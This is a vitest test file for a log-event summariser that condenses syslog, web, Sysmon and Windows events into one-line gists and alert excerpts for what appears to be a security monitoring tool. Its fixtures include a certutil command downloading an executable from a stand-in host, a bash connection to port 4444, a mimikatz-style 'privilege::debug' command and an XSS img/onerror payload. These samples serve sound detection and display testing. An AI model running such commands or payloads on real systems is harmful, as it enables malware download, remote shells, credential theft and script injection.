/** What an event says in one line, for the lists (S50b-02): `src/features/events/gist.ts`. */
import { describe, expect, it } from 'vitest';
import {
  MAX_GIST_LENGTH,
  eventExcerpt,
  eventGist,
  type GistEvent,
} from '../src/features/events/gist';

const event = (message: string, fields: GistEvent['fields'] = {}): GistEvent => ({
  message,
  fields,
});

describe('the gist of an event', () => {
  it('leaves out the time, host and program a syslog line begins with', () => {
    expect(
      eventGist(
        event(
          '2026-12-20T05:14:15.029190-05:00 bastion-01 sshd[56766]: Failed password for root from 203.0.113.45 port 47980 ssh2',
          { 'process.name': 'sshd', 'process.pid': 56766 },
        ),
      ),
    ).toBe('Failed password for root from 203.0.113.45 port 47980 ssh2');
    // Without a pid, and with the indentation sudo writes.
    expect(
      eventGist(
        event('Dec 20 10:55:55 db-01 sudo:   jhuaman : TTY=pts/1 ; COMMAND=/usr/bin/id', {
          'process.name': 'sudo',
        }),
      ),
    ).toBe('COMMAND=/usr/bin/id');
  });

  // S83. In the log of a Windows it is an event 4, whatever it says.
  it('is what OpenSSH said, on a Windows too', () => {
    const payload = 'Failed password for root from 203.0.113.45 port 47980 ssh2';
    const fields = { 'event.code': '4', 'process.name': 'sshd', payload };
    const line = JSON.stringify({ Event: { EventData: { process: 'sshd', payload } } });
    const ofSsh = event(line, { ...fields, 'winlog.channel': 'OpenSSH/Operational' });
    expect(eventGist(ofSsh)).toBe(payload);
    expect(eventExcerpt(ofSsh)).toBe(payload);
    // Another log can have something with that name.
    expect(eventGist(event(line, { ...fields, 'winlog.channel': 'Application' }))).toBe(
      'EventID=4',
    );
  });

  it('shows the request of a web server, its status first', () => {
    expect(
      eventGist(
        event(
          '198.18.188.27 - - [19/Dec/2026:19:35:07 -0500] "GET /search?q=casaca HTTP/1.1" 200',
          {
            'http.request.method': 'GET',
            'url.original': '/search?q=casaca',
            'url.path': '/search',
            'http.response.status_code': 200,
          },
        ),
      ),
    ).toBe('200 GET /search?q=casaca');
  });

  it('shows what a process ran, wrote or reached instead of the JSON it came in', () => {
    const json = '{"EventID":1,"Computer":"ws-0187"}';
    expect(
      eventGist(
        event(json, {
          'process.command_line': 'certutil -urlcache -f http://203.0.113.9/a.exe a.exe',
          'process.name': 'certutil.exe',
          'event.code': '1',
        }),
      ),
    ).toBe('certutil -urlcache -f http://203.0.113.9/a.exe a.exe');
    expect(
      eventGist(event(json, { 'file.path': 'C:\\Temp\\a.exe', 'process.name': 'certutil.exe' })),
    ).toBe('C:\\Temp\\a.exe (certutil.exe)');
    expect(
      eventGist(
        event('<Event><System/></Event>', {
          'destination.ip': '203.0.113.9',
          'destination.port': 4444,
          'process.name': 'bash',
        }),
      ),
    ).toBe('203.0.113.9:4444 (bash)');
  });

  it('names a Windows event by its number and at most three of its values', () => {
    expect(
      eventGist(
        event('{"Event":{}}', {
          'event.code': '4624',
          LogonType: '3',
          AuthenticationPackageName: 'NTLM',
          WorkstationName: '-',
          SubjectUserName: 'soporte',
          Workload: 'x',
        }),
      ),
    ).toBe('EventID=4624 LogonType=3 AuthenticationPackageName=NTLM Workload=x');
  });

  it('falls back to the line itself, trimmed', () => {
    expect(eventGist(event('  something nobody parsed  '))).toBe('something nobody parsed');
    // A program the line does not begin with changes nothing.
    expect(eventGist(event('odd line', { 'process.name': 'sshd' }))).toBe('odd line');
    expect(eventGist(event('{"a":1}'))).toBe('{"a":1}');
    // A line that is only its header is shown whole rather than as nothing.
    expect(eventGist(event('host sshd: ', { 'process.name': 'sshd' }))).toBe('host sshd:');
  });

  it('shows what sudo ran, and the whole text of a line that ran nothing', () => {
    const sudo = (text: string) =>
      eventGist(
        event(`2026-12-22T03:05:54-05:00 app-01 sudo: ${text}`, { 'process.name': 'sudo' }),
      );
    expect(
      sudo(
        'inventario : TTY=pts/0 ; PWD=/srv ; USER=root ; COMMAND=/usr/bin/systemctl status inventario',
      ),
    ).toBe('COMMAND=/usr/bin/systemctl status inventario');
    expect(sudo('pam_unix(sudo:session): session opened for user root(uid=0)')).toBe(
      'pam_unix(sudo:session): session opened for user root(uid=0)',
    );
  });

  it('cuts a very long value, and leaves markup as the text it is', () => {
    const long = eventGist(event(`{"x":1}`, { 'process.command_line': 'a'.repeat(70_000) }));
    expect(long).toHaveLength(MAX_GIST_LENGTH + 1);
    expect(long.endsWith('…')).toBe(true);
    expect(
      eventGist(
        event('x sshd[1]: Invalid user <img src=x onerror=alert(1)> from 203.0.113.9', {
          'process.name': 'sshd',
          'process.pid': 1,
        }),
      ),
    ).toBe('Invalid user <img src=x onerror=alert(1)> from 203.0.113.9');
  });

  it('ignores a field that is empty or not text', () => {
    expect(eventGist(event('plain', { 'http.request.method': null, 'url.path': '/' }))).toBe(
      'plain',
    );
    expect(eventGist(event('plain', { 'process.command_line': '' }))).toBe('plain');
  });
});

describe('the excerpt of an event in an alert', () => {
  it('is the log line as it was received', () => {
    const line = '2026-12-20T05:14:15-05:00 bastion-01 sshd[56766]: Failed password for root';
    expect(eventExcerpt(event(line, { 'process.name': 'sshd', 'process.pid': 56766 }))).toBe(line);
  });

  it('is what a document says, not how it begins', () => {
    const command = 'C:\\Users\\Public\\m.exe "privilege::debug" exit';
    expect(
      eventExcerpt(
        event(
          '{"EventID":1,"Computer":"ws-0187","Channel":"Microsoft-Windows-Sysmon/Operational"}',
          {
            'event.code': 1,
            'process.command_line': command,
          },
        ),
      ),
    ).toBe(command);
  });
});
